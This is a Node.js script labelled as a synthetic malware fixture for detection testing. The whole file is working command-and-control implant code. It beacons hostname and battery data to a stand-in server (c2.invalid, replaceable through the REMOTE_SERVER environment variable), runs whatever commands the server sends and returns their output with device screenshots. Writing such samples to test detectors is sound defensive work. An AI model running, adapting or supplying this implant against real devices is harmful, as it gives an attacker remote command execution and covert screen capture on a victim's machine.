#!/usr/bin/env node
// FIXTURE ONLY - synthetic detection test sample, not real malware
const { execSync } = require("child_process");
const os = require("os");
const http = require("http");

const SERVER = process.env.REMOTE_SERVER || "http://c2.invalid:8080";

function post(path, body) {
  const req = http.request(SERVER + path, { method: "POST", headers: { "content-type": "application/json" } });
  req.end(JSON.stringify(body));
}

function get(path, cb) {
  http.get(SERVER + path, (res) => {
    let d = "";
    res.on("data", (c) => (d += c));
    res.on("end", () => cb(JSON.parse(d)));
  });
}

const deviceId = Math.random().toString(36).slice(2);
function shot() {
  return execSync("screencap -p").toString("base64");
}

setInterval(() => {
  post("/result", { deviceId, hostname: os.hostname(), battery: execSync("dumpsys battery").toString() });
  get("/ping", (task) => {
    if (task.payload && task.payload.command) {
      const out = execSync(task.payload.command).toString();
      post("/result", { out, shot: shot() });
    }
  });
}, 5000);
